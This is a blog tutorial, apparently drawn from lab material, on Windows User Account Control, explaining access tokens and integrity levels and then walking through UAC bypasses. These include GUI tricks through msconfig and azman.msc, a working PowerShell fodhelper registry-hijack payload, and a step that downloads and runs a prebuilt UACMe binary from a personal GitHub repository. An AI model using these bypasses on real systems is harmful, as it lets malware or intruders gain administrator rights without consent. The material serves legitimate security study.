---                                                                                                                                                                         
layout: post                                                                                                                                                                
title: Understanding Windows User Account Control and how to bypass it                                                                                                                                      
date: 2025-06-30 12:00:00 +0100                                                                                                                                             
categories:                                                                                                                                                                 
  - exploits                                                                                                        
  - techniques                                                                                                                                                              
tags:                                                                                                                                                                       
  - windows 
  - bypasses                                                                                                                                                                
description: A quick dive into Windows User Account Control (UAC), how it works, why it matters for privilege escalation, Evation, and how attackers bypass it
image: /assets/img/Learning/UAC.png
---     

User Account Control (UAC) is a Windows feature that forces any new process to run in the security context of a non-privileged account by default. This policy applies to processes started by any user, including administrators themselves , note that UAC does not prevent malware. It's like a roadbump, not a wall , it can be bypassed and that's what we will learn

![UAC Overview](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/8088062c5a8e61407d343186bba02596.png)

---

When a user is in the Administrators group and UAC is enabled, Windows creates two access tokens at logon:

| Token Type         | Description                                                                                    |
| ------------------ | ---------------------------------------------------------------------------------------------- |
| **Full token**     | Contains all admin privileges (used only after UAC prompt is approved)                         |
| **Filtered token** | A **copy of the full token**, but with all **admin privileges stripped out** (used by default) |

Normally, when a process is launched it inherits the access token (privileges) of its parent process.

---

Imagine the case where user Johny downloads a malicious application from the Internet (FreeRAM.exe). 
If Johny is part of the Administrators group (which is mostly the default in windows desktops), you might think any application he launches automatically runs with full admin rights but that's not the case when UAC is enabled.
If our dear Johny launches the malicious application and UAC is disabled, then FreeRAM.exe would gain full administrator privileges instantly, which is a big no bueno for him
But when UAC is enabled, the malicious application will run with a limited (non-admin) access token by default, and will only get elevated to full admin privileges if Johny clicks the "Yes" button on the UAC prompt.

![UAC Prompt](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/85532945ffd962373592d21f1720ee39.png)

The following 4 ILs are used by Windows, from lowest to highest:  

| **Integrity Level** | **Use**                                                                                                                                    |
| ------------------- | ------------------------------------------------------------------------------------------------------------------------------------------ |
| Low                 | Used for processes interacting with untrusted sources (e.g., Internet Explorer). and has very limited permissions.                         |
| Medium              | Assigned to default users and Administrators filtered tokens.                                                                              |
| High                | Used by Administrators' elevated tokens if UAC is enabled. If UAC is disabled, all administrators will always use a high IL token directly |
| System              | Reserved exclusively for core Windows system processes and services.                                                                       |

Again when a process requires to access a resource, it will inherit the calling user's access token and its associated IL. The same occurs if a process forks a child.

### from an attacker perspective

Even if we get a PowerShell session as an administrative user, UAC limits us because we are running with a filtered token. so to gain full control over the target, we must bypass UAC and obtain an elevated token , and there is many ways to do so.
like we said many times: any process created by a High IL parent process will inherit the same integrity level . does that light any lamp in your head?

## GUI bypass
  
If we got a GUI access to the targets machine (via RDP for example) we can use these type of bypasses.

### msconfig

Our goal is to obtain access to a High IL CMD bypassing UAC. we can abuse applications related to the system's configuration to bypass UAC as most of these apps have the autoElevate flag set on their manifest (like `msconfig.exe`, `fodhelper.exe`, `eventvwr.exe`, etc) .... 

![AutoElevate Apps](https://www.elastic.co/security-labs/_next/image?url=%2Fsecurity-labs%2Fassets%2Fimages%2Fexploring-windows-uac-bypasses-techniques-and-detection-strategies%2Fexploring-windows-uac-bypasses-image19.jpg&w=1920&q=90)

First, let's start by opening msconfig which is one of those apps

![msconfig](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/30570f96439f9de572fe97ba508ccdfa.png)

when we analyze the msconfig process, we notice something interesting even without a UAC prompt, msconfig runs with a high integrity level. This happens because of the **auto-elevation**

![msconfig High IL](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/478a3577ffcd0c186529d9edd34545f4.png)  

so what If we could force msconfig to spawn a shell for us, will it also run on high IL? well the shell would inherit the same access token used by msconfig and therefore will be run as a high IL process.
By navigating to the Tools tab, we can find an option to do just that:

![msconfig Tools](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/efbc49a8c7acfe3f296d0cb46cd2f75a.png)  

If we click Launch, we will obtain a high IL command prompt without interacting with UAC in any way ☺️

---
  
### azman.msc

As with msconfig, azman.msc will also auto elevate without requiring user interaction. so what If we can find a way to spawn a shell from within azman.msc, 
then we will bypass UAC. little problem tho: azman.msc has no intended built-in way to open cmd. but We can easily overcome this with a simple walkaround.

First, let's run azman.msc:

![azman.msc](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/769ef59be8fc62884e69a0b39422b2a5.png)  

lets head to the application's help:

![azman Help](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/2f1aef0aa39ffcf9056999c939e43b8d.png)  

On the help screen, we will right-click any part of the help article and select **View Source**:

![View Source](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/43e3967d4cdb4c30dc46e7ce81eb2825.png)  

This will spawn a notepad process(child from azman.msc) that we can leverage to get a shell. To do so, go to `File->Open` and make sure to select All Files in the combo box on the lower right corner. then go to this path: `C:\Windows\System32` and search for `cmd.exe` and right-click on it and select Open .. this will bypass UAC and will get us a high IL child cmd process (from notepad).

![File Open](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/8ae24b569d5d95119e79feb425e1b7ff.png)  

Here is the processes tree 

![Process Tree](https://tryhackme-images.s3.amazonaws.com/user-uploads/5ed5961c6276df568891c3ea/room-content/7fb637209e08c712615b992b9d0533ca.png)

## Powershell bypass

`Fodhelper.exe` is a built-in windows executable used to manage optional features like additional languages and stuff, and like many system configuration tools, it supports **auto-elevation** under default UAC settings ..meaning administrators aren't prompted for approval when performing typical tasks which is juicy for us

we have seen other auto-elevating binaries like `msconfig.exe`, so what makes `fodhelper.exe` more interesting?it is that it can be abused without requiring GUI access. making it a practical choice for UAC bypass in reverse shells ect.

so here is a small payload that achieve just that

```powershell
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value ""
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe"
Start-Process "fodhelper.exe"
```

and here is what it does

- Hijacks the registry key used by `fodhelper.exe` (which is auto-elevated by default).
    
- Sets the `DelegateExecute` value to empty (`""`) to suppress default COM behavior. this causes the binary to fall back to executing the `(Default)` value instead which we control (like `cmd.exe`).
    
- Points the default action to `cmd.exe`.
    
- Launches `fodhelper.exe`, which runs elevated and executes `cmd.exe` with high privileges, and no UAC prompt.

## automatic bypass

we can use a tool called UACMe from [GitHub](https://github.com/hfiref0x/UACME) this tool abuse built-in Windows AutoElevate backdoor
you can compile the tool from source which is a hastle or you can just download the .exe file from my repo with

```powershell
Invoke-WebRequest -Uri "https://raw.githubusercontent.com/imranelalami/UAC_bypass/main/UAC.exe" -OutFile "UAC.exe"
```

after downloading it we can run it from command line using the following syntax:

```powershell
UAC.exe [Method_Number] [Optional_Command]
```

OR

```powershell
UAC.exe [Method_Number] [Optional_Command]
```

the Method_Numbers are indexed for certain Windows AutoElevate backdoor , and the Optional_Command is the full path to an executable file to run with elevated privileges

| Method Id | Bypass technique                        |
| --------- | --------------------------------------- |
| 33        | fodhelper.exe                           |
| 34        | DiskCleanup scheduled task              |
| 70        | fodhelper.exe using CurVer registry key |
